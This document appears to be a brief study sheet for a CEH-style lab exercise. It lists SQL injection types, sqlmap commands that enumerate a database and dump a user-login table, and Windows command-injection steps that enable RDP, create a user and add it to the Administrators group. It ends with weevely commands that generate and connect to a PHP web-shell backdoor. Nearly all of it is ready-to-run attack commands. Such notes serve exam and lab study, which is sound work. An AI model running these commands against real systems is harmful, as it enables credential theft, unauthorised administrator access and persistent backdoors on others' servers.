
Target: DB, Table, Column, and flag are hidden within the data.

## SQLi type

- inband: The entry point is the same as the output point.

- blind: an entry point, but no output.

- oob:
    
    - MySQL sends DNS
    
    - oracle 發 HTTP

## Detect

```bash
id=4-3
```

## SQL Injection

```bash
sqlmap -u <url> --cookie="user=12343"
sqlmap -r r.txt
sqlmap -r r.txt --dbs
sqlmap -r r.txt -D moveiscope --tables
sqlmap -r r.txt -D moveiscope -T User_Login --columns
sqlmap -r r.txt -D moveiscope -T User_Login --columns --technique=B
sqlmap -r r.txt -D moveiscope -T User_Login --dump --technique=B
```

```bash
The list of techniques with its letters is as follows:

B: Boolean-based blind
E: Error-based
U: Union query-based
S: Stacked queries
T: Time-based blind
Q: Inline queries
```

## Command Injection

- I want RDP

```bash
netstat -an | findstr :3389
```

- open 3389

```bash
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

- add cehp user

```bash
net user cehp /add
```

- view users

```bash
net users
```

- add into admin group

```bash
 net localgroup Administrators cehp /add
```

- view group

```bash
net localgroup Administrators
```

## Upload File

```bash
weevely generate cehp backdoor.php
```

```bash
weevely <url> cehp
```